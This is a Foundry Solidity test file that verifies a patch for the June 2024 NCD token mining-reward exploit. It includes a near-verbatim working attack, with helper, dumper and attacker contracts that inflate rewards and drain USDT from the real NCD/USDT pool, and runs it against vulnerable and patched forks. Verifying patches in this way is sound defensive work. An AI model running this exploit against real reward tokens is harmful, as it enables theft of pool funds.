// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the NCD (June 2024) mining-reward exploit.
//
// The fix (patch/fix.diff): doReward() pays 1.5%/day on mineBalance, the balance the
// address held since its reward clock started, instead of on its current _balances.
// Outflows lower mineBalance; tokens received after the clock started do not raise it
// until the next claim. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/NCD.sol) compiled with the on-chain contract's exact compiler settings;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-06-NCD_exp --match-path test/NCD_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface INcdLike is IERC20Like {
    function mineStartTime(address) external view returns (uint256);
}

interface IPairLike {
    function skim(address to) external;
}

interface IRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

INcdLike constant NCD = INcdLike(0x9601313572eCd84B6B42DBC3e47bc54f8177558E);
IERC20Like constant USDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IRouterLike constant ROUTER = IRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IPairLike constant PAIR = IPairLike(0x94Bb269518Ad17F1C10C85E600BDE481d4999bfF);

// --- the DeFiHackLabs attack from test/NCD_exp.sol, verbatim apart from the names ---

contract RewardHelper {
    function preStartTimeRewards() public {
        PAIR.skim(address(this));
        NCD.transfer(address(PAIR), NCD.balanceOf(address(this)) * 5 / 100);
        NCD.transfer(msg.sender, NCD.balanceOf(address(this)));
        require(NCD.mineStartTime(address(this)) > 0);
    }

    function ack() public {
        NCD.transfer(msg.sender, NCD.balanceOf(address(this)));
        NCD.transfer(msg.sender, NCD.balanceOf(address(this)));
    }
}

contract Dumper {
    function withdraw() public {
        USDT.approve(address(ROUTER), type(uint256).max);
        NCD.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(NCD);
        path[1] = address(USDT);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            NCD.balanceOf(address(this)) * 5 / 100, 0, path, address(this), type(uint256).max
        );
        NCD.transfer(msg.sender, NCD.balanceOf(address(this)));
        USDT.transfer(msg.sender, USDT.balanceOf(address(this)));
    }
}

/// The attacker. The PoC's single test function is split into calls (seed + register,
/// then after the 1-day warp: load + cycle, dump in rounds, repay) because each external
/// call from the test is capped at the fork block's gas limit (~138M) and the dump loop
/// alone needs more than that.
contract NcdAttacker {
    RewardHelper[] helpers;
    uint256 public stackBeforeCycle;
    uint256 public stackAfterCycle;

    function phase1() external {
        USDT.approve(address(ROUTER), type(uint256).max);
        NCD.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(10 ether, 0, _buyPath(), address(this), type(uint256).max);
        NCD.transfer(address(PAIR), NCD.balanceOf(address(this)) * 5 / 100);
        for (uint256 i = 0; i < 100; i++) {
            RewardHelper h = new RewardHelper();
            h.preStartTimeRewards();
            helpers.push(h);
        }
    }

    function loadAndCycle() external {
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            10_000 ether, 0, _buyPath(), address(this), type(uint256).max
        );
        stackBeforeCycle = NCD.balanceOf(address(this));
        for (uint256 i = 0; i < helpers.length; i++) {
            NCD.transfer(address(helpers[i]), NCD.balanceOf(address(this)));
            helpers[i].ack();
        }
        stackAfterCycle = NCD.balanceOf(address(this));
    }

    /// The PoC's `while (balance > 1000 ether)` dump loop, at most `rounds` dumpers per call.
    function dump(uint256 rounds) external returns (bool done) {
        for (uint256 i = 0; i < rounds && NCD.balanceOf(address(this)) > 1000 ether; i++) {
            Dumper d = new Dumper();
            NCD.transfer(address(d), NCD.balanceOf(address(this)));
            d.withdraw();
        }
        return NCD.balanceOf(address(this)) <= 1000 ether;
    }

    function repay() external {
        USDT.transfer(address(0xdead), 10_030 ether); // repay the modeled flash loan
        USDT.transfer(msg.sender, USDT.balanceOf(address(this)));
    }

    function _buyPath() internal pure returns (address[] memory path) {
        path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(NCD);
    }
}

contract NcdPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x9601313572ecd84b6b42dbc3e47bc54f8177558e.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 39_253_639);
        vm.label(address(NCD), "NCD");
        vm.label(address(USDT), "USDT");
        vm.label(address(PAIR), "NCD/USDT pair");
    }

    function _applyPatch() internal {
        vm.etch(address(NCD), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _phase1() internal returns (NcdAttacker attacker) {
        // CREATE2: the test contract's CREATE addresses already hold code in anvil_state.json
        // (the same CreateCollision that makes the original test fail offline).
        attacker = new NcdAttacker{salt: bytes32(uint256(0x4e4344))}();
        deal(address(USDT), address(attacker), 10 ether);
        attacker.phase1();
        vm.warp(block.timestamp + 1 days);
        deal(address(USDT), address(attacker), 10_000 ether); // "flash loan", set like the PoC's deal()
    }

    function _loadCycleDump(NcdAttacker attacker) internal {
        attacker.loadAndCycle();
        while (!attacker.dump(40)) {}
    }

    /// Control: the unpatched token mints the stack up ~4.5x and the pool is drained.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 pairUsdtBefore = USDT.balanceOf(address(PAIR));
        uint256 mineBefore = USDT.balanceOf(address(this)); // the test address holds some USDT in the fork state
        NcdAttacker attacker = _phase1();
        _loadCycleDump(attacker);
        attacker.repay();
        uint256 profit = USDT.balanceOf(address(this)) - mineBefore;
        emit log_named_decimal_uint("vulnerable: NCD stack before the 100-helper cycle", attacker.stackBeforeCycle(), 18);
        emit log_named_decimal_uint("vulnerable: NCD stack after the 100-helper cycle", attacker.stackAfterCycle(), 18);
        emit log_named_decimal_uint("vulnerable: attacker profit (USDT)", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", USDT.balanceOf(address(PAIR)), 18);
        assertGt(attacker.stackAfterCycle(), attacker.stackBeforeCycle() * 4, "stack inflated");
        assertGt(profit, 6_000 ether, "vulnerable NCD should be drained");
        assertLt(USDT.balanceOf(address(PAIR)), pairUsdtBefore - 6_000 ether, "pool loses USDT");
    }

    /// The patched token: the same attack mints only the attacker's honest 1-day reward on its
    /// seed position, the dump returns less USDT than was spent, and the repayment reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdtBefore = USDT.balanceOf(address(PAIR));
        uint256 mineBefore = USDT.balanceOf(address(this)); // the test address holds some USDT in the fork state
        NcdAttacker attacker = _phase1();
        uint256 seedHeld = NCD.balanceOf(address(attacker)); // held through the 1-day warp
        _loadCycleDump(attacker);
        uint256 recovered = USDT.balanceOf(address(attacker));

        emit log_named_decimal_uint("patched: attacker NCD held through the day (seed)", seedHeld, 18);
        emit log_named_decimal_uint("patched: NCD stack before the 100-helper cycle", attacker.stackBeforeCycle(), 18);
        emit log_named_decimal_uint("patched: NCD stack after the 100-helper cycle", attacker.stackAfterCycle(), 18);
        emit log_named_decimal_uint("patched: USDT recovered by the dump (repay needs 10,030)", recovered, 18);
        // The cycle adds at most the 1.5% daily reward on the seed the attacker really held.
        assertLe(attacker.stackAfterCycle(), attacker.stackBeforeCycle() + seedHeld * 15 / 1000, "cycle mints nothing extra");
        assertLt(recovered, 10_010 ether, "dump returns less USDT than the attacker spent");

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.repay();

        assertEq(USDT.balanceOf(address(this)), mineBefore, "attacker gets no USDT");
        assertGe(USDT.balanceOf(address(PAIR)), pairUsdtBefore, "pool keeps its USDT");
        emit log_named_decimal_uint("patched: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("patched: pair USDT after", USDT.balanceOf(address(PAIR)), 18);
    }

    /// The patch keeps mining working: a buyer who holds for a day earns 1.5% of what it held,
    /// tokens received after its clock started earn nothing until the next period.
    function test_patched_holderStillEarnsDailyReward() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(USDT), alice, 100 ether);

        vm.startPrank(alice);
        USDT.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(NCD);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(100 ether, 0, path, alice, type(uint256).max);
        vm.stopPrank();
        uint256 held = NCD.balanceOf(alice);
        assertGt(held, 0);
        assertEq(NCD.mineStartTime(alice), block.timestamp, "buy starts alice's reward clock");

        vm.warp(block.timestamp + 1 days);
        // An extra 1,000,000 NCD lands on alice after her clock started: it must not earn this period.
        deal(address(NCD), address(this), 1_000_000 ether);
        NCD.transfer(alice, 1_000_000 ether);

        vm.prank(alice);
        NCD.transfer(bob, 1 ether); // claim: doReward(alice)
        uint256 expectedReward = held * 15 / 1000;
        emit log_named_decimal_uint("patched: alice held for 1 day", held, 18);
        emit log_named_decimal_uint("patched: alice's reward", NCD.balanceOf(alice) + 1 ether - held - 1_000_000 ether, 18);
        assertEq(NCD.balanceOf(alice), held + 1_000_000 ether + expectedReward - 1 ether, "reward = 1.5% of the held balance only");
        assertEq(NCD.balanceOf(bob), 1 ether, "transfer delivered");

        // Next period starts from the whole balance: a second day pays on it.
        uint256 balanceNow = NCD.balanceOf(alice);
        vm.warp(block.timestamp + 1 days);
        vm.prank(alice);
        NCD.transfer(bob, 1 ether);
        assertEq(NCD.balanceOf(alice), balanceNow + balanceNow * 15 / 1000 - 1 ether, "second day pays 1.5% of the full balance");
    }
}
